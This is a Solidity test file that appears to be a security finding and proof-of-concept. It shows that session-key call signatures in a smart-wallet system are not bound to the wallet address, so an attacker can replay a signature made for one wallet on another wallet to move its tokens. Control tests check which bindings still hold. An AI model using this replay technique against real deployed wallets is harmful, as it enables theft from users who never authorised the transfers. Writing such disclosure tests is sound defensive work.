// SPDX-License-Identifier: Apache-2.0
pragma solidity ^0.8.27;

/*
 * GCV-H2 / fuzz INV-04: a session call signature is not bound to the wallet.
 *
 * SessionSig.hashCallWithReplayProtection (src/extensions/sessions/SessionSig.sol:406-419) hashes
 * (chainid|0, space, nonce, callIdx, hashCall(call)) only: no wallet address, no SessionManager address.
 * Attestations (implicit/Attestation.sol) carry no wallet either, and SessionManager.recoverSapientSignature
 * returns a payload-independent session image hash. So a call signed by session key K for wallet A at
 * (space S, nonce N) also validates on any wallet B whose session tree authorises K (explicit) or trusts the
 * identity signer that attested K (implicit), as long as B's nonce in S is N.
 *
 * Realistic situations that create the precondition:
 *  - Explicit: a dapp / backend holds ONE session key K and asks each user (or one user's several wallets)
 *    to grant K a permission (e.g. "K may call Token.transfer, amount <= 500"). Every wallet that granted K
 *    can then be driven by any signature K ever produced for any of them.
 *  - Implicit: one user has two wallets that use the same identity signer (same login), and a dapp's implicit
 *    session key K attested by that identity signer is used with wallet A; the attestation and K's call
 *    signatures are accepted by wallet B too.
 * Wallet A and B here have DIFFERENT owners and DIFFERENT session trees (different blacklists); they only share
 * the K permission node / identity signer node. The attacker (a relayer or mempool observer, address 0xBAD) never
 * holds K, the identity key, or any owner key: it re-wraps A's published session signature with B's (public)
 * session configuration and submits it to B.
 *
 * Shrunk fuzzer sequence (SessionInvariants.t.sol): implicitAct(0, x) on A, then attackerReplayOnB().
 */
import { Test } from "forge-std/Test.sol";

import { Factory } from "src/Factory.sol";
import { Stage1Module } from "src/Stage1Module.sol";
import { SessionManager } from "src/extensions/sessions/SessionManager.sol";
import { ParameterOperation, ParameterRule, Permission } from "src/extensions/sessions/explicit/Permission.sol";
import { Attestation, AuthData, LibAttestation } from "src/extensions/sessions/implicit/Attestation.sol";
import { Payload } from "src/modules/Payload.sol";

import { ScsiLib } from "./invariants/ScsiBase.sol";
import { ImplicitTarget, SessLib } from "./invariants/SessionInvariants.t.sol";

interface IWallet {

  function execute(bytes calldata, bytes calldata) external payable;
  function readNonce(uint256) external view returns (uint256);

}

contract GcvH2Token {

  mapping(address => uint256) public balanceOf;

  function mint(address to, uint256 amt) external {
    balanceOf[to] += amt;
  }

  function transfer(address to, uint256 amt) external returns (bool) {
    require(balanceOf[msg.sender] >= amt, "balance");
    balanceOf[msg.sender] -= amt;
    balanceOf[to] += amt;
    return true;
  }

}

contract GCV_H2_Test is Test {

  Factory factory;
  Stage1Module module;
  SessionManager sm;
  GcvH2Token token;
  ImplicitTarget dapp;

  uint256 constant SESSION_PK = 0x5E55; // explicit session key K (held by the dapp backend)
  uint256 constant IMPLICIT_PK = 0x1A11; // implicit session key K' (dapp browser key)
  uint256 constant IDENTITY_PK = 0x1D; // identity signer (user login) that attests K'
  address sessionKey;
  address implicitKey;
  address identity;

  address ownerA = address(0xA0);
  address ownerB = address(0xB0);
  address merchant = address(0x3E3C);
  address attacker = address(0xBAD);

  bytes cfgA; // session configuration encodings (different blacklists)
  bytes cfgB;
  bytes32 rootA;
  bytes32 rootB;
  address walletA;
  address walletB;

  uint256 constant SPACE = 7;

  function setUp() public {
    factory = new Factory();
    module = new Stage1Module(address(factory), address(0));
    sm = new SessionManager();
    token = new GcvH2Token();
    dapp = new ImplicitTarget();
    sessionKey = vm.addr(SESSION_PK);
    implicitKey = vm.addr(IMPLICIT_PK);
    identity = vm.addr(IDENTITY_PK);

    // K may call token.transfer with amount <= 500 (non-cumulative rule on calldata word at offset 36)
    Permission[] memory perms = new Permission[](1);
    perms[0].target = address(token);
    perms[0].rules = new ParameterRule[](1);
    perms[0].rules[0] = ParameterRule({
      cumulative: false,
      operation: ParameterOperation.LESS_THAN_OR_EQUAL,
      value: bytes32(uint256(500)),
      offset: 36,
      mask: bytes32(type(uint256).max)
    });
    bytes memory permBody = SessLib.encodeSessionPerms(sessionKey, 0, 0, uint64(block.timestamp + 10 days), perms);

    (cfgA, rootA) = _cfg(permBody, address(0xB1A));
    (cfgB, rootB) = _cfg(permBody, address(0xB1B));
    assertTrue(rootA != rootB, "session trees differ");

    walletA = factory.deploy(address(module), ScsiLib.imageHash(_leaves(ownerA, rootA), 1, 0, address(0)));
    walletB = factory.deploy(address(module), ScsiLib.imageHash(_leaves(ownerB, rootB), 1, 0, address(0)));
    token.mint(walletA, 1000);
    token.mint(walletB, 1000);
  }

  // ------------------------------------------------------------------ helpers

  function _cfg(bytes memory permBody, address blacklisted) internal view returns (bytes memory cfg, bytes32 root) {
    bytes32 l1 = keccak256(abi.encodePacked(uint8(0), permBody));
    bytes32 l2 = keccak256(abi.encodePacked(uint8(3), blacklisted));
    bytes32 l3 = keccak256(abi.encodePacked(uint8(4), identity));
    root = keccak256(abi.encodePacked(keccak256(abi.encodePacked(l1, l2)), l3));
    cfg = abi.encodePacked(uint8(0x00), permBody, uint8(0x31), blacklisted, uint8(0x40), identity);
  }

  function _leaves(address owner, bytes32 sessRoot) internal view returns (ScsiLib.Leaf[] memory l) {
    l = new ScsiLib.Leaf[](2);
    l[0] = ScsiLib.Leaf(ScsiLib.LEAF_ECDSA, owner, 1, bytes32(0));
    l[1] = ScsiLib.Leaf(ScsiLib.LEAF_SAPIENT, address(sm), 1, sessRoot);
  }

  /// wallet signature: owner leaf NOT signing, session-manager sapient leaf carries the session signature
  function _walletSig(address owner, bytes32 sessRoot, bytes memory sessionSig) internal view returns (bytes memory) {
    bytes[] memory parts = new bytes[](2);
    parts[1] = sessionSig;
    return ScsiLib.encodeSig(_leaves(owner, sessRoot), parts, 1, 0);
  }

  /// session signature = config || attestations || (flag, callSig) per call
  function _sessionSig(
    bytes memory cfg,
    bytes memory att,
    uint8 attCount,
    uint8 flag,
    bytes memory callSig
  ) internal pure returns (bytes memory) {
    return abi.encodePacked(uint24(cfg.length), cfg, attCount, att, flag, callSig);
  }

  function _attestationBlob() internal pure returns (bytes memory) {
    Attestation memory a;
    a.approvedSigner = vm.addr(IMPLICIT_PK);
    a.identityType = bytes4(0x00000001);
    a.issuerHash = keccak256("issuer");
    a.audienceHash = keccak256("audience");
    a.applicationData = hex"";
    a.authData = AuthData({ redirectUrl: "https://dapp.example", issuedAt: 1 });
    return abi.encodePacked(LibAttestation.toPacked(a), ScsiLib.signCompact(IDENTITY_PK, LibAttestation.toHash(a)));
  }

  function _one(
    Payload.Call memory c
  ) internal pure returns (Payload.Call[] memory calls) {
    calls = new Payload.Call[](1);
    calls[0] = c;
  }

  /// K signs call 0 of (space, nonce) - the signed hash contains no wallet address
  function _signCall(uint256 pk, uint256 space, uint256 nonce, Payload.Call[] memory calls)
    internal
    view
    returns (bytes memory)
  {
    Payload.Decoded memory d = ScsiLib.decoded(space, nonce, calls);
    return ScsiLib.signCompact(pk, SessLib.callHash(d, 0));
  }

  function _transferCall() internal view returns (Payload.Call[] memory) {
    return _one(ScsiLib.call_(address(token), 0, abi.encodeCall(GcvH2Token.transfer, (merchant, 400))));
  }

  // ------------------------------------------------------------------ explicit session: token theft from B

  function test_GCV_H2_explicit_sessionSigForA_movesTokensOfB() public {
    Payload.Call[] memory calls = _transferCall();
    // Session key K signs "pay merchant 400" for wallet A only.
    bytes memory callSigK = _signCall(SESSION_PK, SPACE, 0, calls);
    bytes memory sigForA = _walletSig(ownerA, rootA, _sessionSig(cfgA, "", 0, 0x00, callSigK));

    // The legitimate relayer executes K's payload on wallet A.
    vm.prank(address(0xBEEF));
    IWallet(walletA).execute(ScsiLib.pack(SPACE, 0, calls), sigForA);
    assertEq(token.balanceOf(walletA), 600);
    assertEq(token.balanceOf(merchant), 400);
    assertEq(IWallet(walletA).readNonce(SPACE), 1);

    // Attacker reads A's tx from chain, re-wraps K's call signature with B's public session config
    // and submits it to B. Neither ownerB nor K signed anything for B.
    bytes memory sigForB = _walletSig(ownerB, rootB, _sessionSig(cfgB, "", 0, 0x00, callSigK));
    assertEq(IWallet(walletB).readNonce(SPACE), 0);
    vm.prank(attacker);
    IWallet(walletB).execute(ScsiLib.pack(SPACE, 0, calls), sigForB);

    // IMPACT: wallet B paid the merchant 400 tokens it never authorised.
    assertEq(token.balanceOf(walletB), 600, "B's tokens moved by A's session signature");
    assertEq(token.balanceOf(merchant), 800);
    assertEq(IWallet(walletB).readNonce(SPACE), 1, "B's nonce consumed");
  }

  /// Control: tampering with the call (recipient merchant -> attacker, still within K's permission) breaks the signature.
  function test_control_tamperedCall_fails() public {
    Payload.Call[] memory calls = _transferCall();
    bytes memory callSigK = _signCall(SESSION_PK, SPACE, 0, calls);
    bytes memory sigForB = _walletSig(ownerB, rootB, _sessionSig(cfgB, "", 0, 0x00, callSigK));
    Payload.Call[] memory tampered =
      _one(ScsiLib.call_(address(token), 0, abi.encodeCall(GcvH2Token.transfer, (attacker, 400))));
    vm.prank(attacker);
    vm.expectRevert();
    IWallet(walletB).execute(ScsiLib.pack(SPACE, 0, tampered), sigForB);
    assertEq(token.balanceOf(walletB), 1000, "B untouched");
    assertEq(IWallet(walletB).readNonce(SPACE), 0);
  }

  // ------------------------------------------------------------------ implicit session (fuzzer's shrunk sequence)

  function test_GCV_H2_implicit_fuzzerSequence_A_then_replayOnB() public {
    uint256 tag = 1;
    Payload.Call[] memory calls = _one(ScsiLib.call_(address(dapp), 0, abi.encodeCall(ImplicitTarget.act, (tag))));
    bytes memory att = _attestationBlob();
    bytes memory callSigK2 = _signCall(IMPLICIT_PK, SPACE, 0, calls);

    // implicitAct(0, x) on wallet A
    vm.prank(address(0xBEEF));
    IWallet(walletA).execute(
      ScsiLib.pack(SPACE, 0, calls), _walletSig(ownerA, rootA, _sessionSig(cfgA, att, 1, 0x80, callSigK2))
    );
    assertEq(dapp.hits(walletA, tag), 1);

    // attackerReplayOnB(): same attestation + call signature, B's session config
    vm.prank(attacker);
    IWallet(walletB).execute(
      ScsiLib.pack(SPACE, 0, calls), _walletSig(ownerB, rootB, _sessionSig(cfgB, att, 1, 0x80, callSigK2))
    );
    // IMPACT: the dapp saw an implicit-session action from wallet B that only wallet A's session signed.
    assertEq(dapp.hits(walletB, tag), 1, "implicit call signed for A executed on B");
    assertEq(IWallet(walletB).readNonce(SPACE), 1, "B's nonce consumed");
  }

  // ------------------------------------------------------------------ controls

  /// The signature IS bound to (space, nonce): copying it into a payload with another space fails on B.
  function test_control_differentSpaceOrNonce_fails() public {
    Payload.Call[] memory calls = _transferCall();
    bytes memory callSigK = _signCall(SESSION_PK, SPACE, 0, calls);
    bytes memory sigForB = _walletSig(ownerB, rootB, _sessionSig(cfgB, "", 0, 0x00, callSigK));

    // different space (B's nonce there is also 0, so only the signed hash differs)
    vm.prank(attacker);
    vm.expectRevert();
    IWallet(walletB).execute(ScsiLib.pack(SPACE + 1, 0, calls), sigForB);

    // signature made for nonce 1 cannot run at B's nonce 1 if it was signed for nonce 0 (and vice versa)
    bytes memory callSigN1 = _signCall(SESSION_PK, SPACE, 1, calls);
    vm.prank(attacker);
    vm.expectRevert();
    IWallet(walletB).execute(
      ScsiLib.pack(SPACE, 0, calls), _walletSig(ownerB, rootB, _sessionSig(cfgB, "", 0, 0x00, callSigN1))
    );
    assertEq(token.balanceOf(walletB), 1000, "B untouched");
  }

  /// The signature IS bound to the chain: replay after a chain change fails.
  function test_control_differentChain_fails() public {
    Payload.Call[] memory calls = _transferCall();
    bytes memory callSigK = _signCall(SESSION_PK, SPACE, 0, calls);
    bytes memory sigForB = _walletSig(ownerB, rootB, _sessionSig(cfgB, "", 0, 0x00, callSigK));
    vm.chainId(block.chainid + 1);
    vm.prank(attacker);
    vm.expectRevert();
    IWallet(walletB).execute(ScsiLib.pack(SPACE, 0, calls), sigForB);
    assertEq(token.balanceOf(walletB), 1000, "B untouched");
  }

  /// A third wallet whose session tree does not authorise K is not affected.
  function test_control_walletWithoutK_fails() public {
    Permission[] memory perms = new Permission[](1);
    perms[0].target = address(token);
    bytes memory otherBody =
      SessLib.encodeSessionPerms(address(0xC0FFEE), 0, 0, uint64(block.timestamp + 10 days), perms);
    (bytes memory cfgC, bytes32 rootC) = _cfg(otherBody, address(0xB1C));
    address walletC = factory.deploy(address(module), ScsiLib.imageHash(_leaves(address(0xC0), rootC), 1, 0, address(0)));
    token.mint(walletC, 1000);

    Payload.Call[] memory calls = _transferCall();
    bytes memory callSigK = _signCall(SESSION_PK, SPACE, 0, calls);
    vm.prank(attacker);
    vm.expectRevert();
    IWallet(walletC).execute(
      ScsiLib.pack(SPACE, 0, calls), _walletSig(address(0xC0), rootC, _sessionSig(cfgC, "", 0, 0x00, callSigK))
    );
    assertEq(token.balanceOf(walletC), 1000);
  }

}
